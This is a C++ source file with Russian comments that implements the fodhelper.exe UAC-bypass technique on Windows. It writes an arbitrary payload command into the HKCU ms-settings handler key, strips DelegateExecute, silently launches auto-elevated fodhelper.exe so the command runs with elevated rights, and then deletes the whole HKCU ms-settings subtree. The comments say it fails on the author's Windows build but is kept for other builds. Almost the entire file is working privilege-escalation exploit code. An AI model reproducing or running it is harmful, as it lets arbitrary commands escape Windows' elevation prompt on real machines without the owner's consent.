// 03_fodhelper — перехват через HKCU\Software\Classes\ms-settings
//
// Классический метод: auto-elevated fodhelper.exe разбирает URI ms-settings:
// и берёт команду из HKCU-переопределения. Записывает ключ, запускает
// fodhelper, чистит за собой.
//
// НА ЭТОМ ХОСТЕ (22631.5909) НЕ РАБОТАЕТ: HKLM-ключ несёт
//   DelegateExecute = {4ed3a719-cea8-4bd9-910d-e252f997afc2}
// который уводит URI в пакетное приложение «Параметры» мимо shell-команды.
// Убрать DelegateExecute можно только записью в HKLM, для чего нужны права,
// которых у нас и нет. Оставлено как альтернатива для других сборок.
//
// Сборка: build.cmd
// Использование: fodhelper.exe "whoami /groups"

#define _WIN32_WINNT 0x0A00
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <shellapi.h>
#include <io.h>
#include <fcntl.h>
#include <cstdio>
#include <string>
#include <vector>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "shell32.lib")

static void setReg(const wchar_t *sub, const wchar_t *name, const wchar_t *value)
{
    HKEY hk = nullptr;
    if (RegCreateKeyExW(HKEY_CURRENT_USER, sub, 0, nullptr, 0, KEY_WRITE, nullptr, &hk, nullptr)
        == ERROR_SUCCESS)
    {
        RegSetValueExW(hk, name, 0, REG_SZ,
                       reinterpret_cast<const BYTE *>(value),
                       static_cast<DWORD>((wcslen(value) + 1) * sizeof(wchar_t)));
        RegCloseKey(hk);
    }
}

// Удаляет ветку целиком через родительский ключ: RegDeleteTreeW с относительным
// именем сносит всё поддерево одной операцией.
static void deleteRegTree(const wchar_t *sub)
{
    std::wstring path = sub;
    const size_t pos = path.find_last_of(L'\\');
    std::wstring parentPath = (pos == std::wstring::npos) ? L"" : path.substr(0, pos);
    std::wstring leaf = (pos == std::wstring::npos) ? path : path.substr(pos + 1);

    HKEY parent = nullptr;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, parentPath.c_str(), 0, KEY_ALL_ACCESS, &parent)
        == ERROR_SUCCESS)
    {
        RegDeleteTreeW(parent, leaf.c_str());   // сносит всё поддерево
        RegCloseKey(parent);
    }
    // добиваем сам лист, если он остался пустым
    RegDeleteKeyW(HKEY_CURRENT_USER, sub);
}

int wmain(int argc, wchar_t **argv)
{
    SetConsoleOutputCP(CP_UTF8);
    _setmode(_fileno(stdout), _O_U8TEXT);

    // На этом хосте метод заблокирован DelegateExecute и вдобавок поднимает
    // видимый запрос UAC. Чтобы случайно не спамить окнами — только по --force.
    bool force = false;
    for (int i = 1; i < argc; ++i)
        if (_wcsicmp(argv[i], L"--force") == 0) force = true;

    if (!force)
    {
        wprintf(L"03_fodhelper — метод заблокирован на этой сборке Windows.\n\n");
        wprintf(L"Причина: HKLM\\Software\\Classes\\ms-settings\\Shell\\Open\\command\n");
        wprintf(L"содержит DelegateExecute = {4ed3a719-cea8-4bd9-910d-e252f997afc2},\n");
        wprintf(L"которое уводит URI в пакетное приложение «Параметры» мимо shell-команды.\n\n");
        wprintf(L"Более того, запуск fodhelper.exe поднимает видимое окно UAC.\n");
        wprintf(L"Если всё равно нужно попробовать — запусти с --force.\n");
        return 1;
    }

    std::wstring payload;
    for (int i = 1; i < argc; ++i)
    {
        if (!payload.empty()) payload += L' ';
        payload += argv[i];
    }
    if (payload.empty())
        payload = L"C:\\Windows\\System32\\cmd.exe";

    const wchar_t *key = L"Software\\Classes\\ms-settings\\Shell\\Open\\command";
    std::wstring cmd = L"C:\\Windows\\System32\\cmd.exe /c " + payload;

    wprintf(L"[*] пишу HKCU-перехват\n");
    setReg(key, nullptr, cmd.c_str());
    setReg(key, L"DelegateExecute", L"");   // пытаемся снять делегирование

    wprintf(L"[*] запускаю fodhelper.exe\n");
    SHELLEXECUTEINFOW sei{};
    sei.cbSize = sizeof(sei);
    sei.fMask = SEE_MASK_NOCLOSEPROCESS;
    sei.lpFile = L"C:\\Windows\\System32\\fodhelper.exe";
    sei.lpParameters = L"ms-settings:";
    sei.nShow = SW_HIDE;
    BOOL ok = ShellExecuteExW(&sei);
    wprintf(L"    ShellExecuteEx %d\n", ok);

    if (ok && sei.hProcess)
    {
        WaitForSingleObject(sei.hProcess, 6000);
        CloseHandle(sei.hProcess);
    }
    Sleep(1500);

    wprintf(L"[*] чищу перехват\n");
    deleteRegTree(L"Software\\Classes\\ms-settings");

    wprintf(L"[*] если команда не выполнилась — метод заблокирован DelegateExecute\n");
    return ok ? 0 : 1;
}
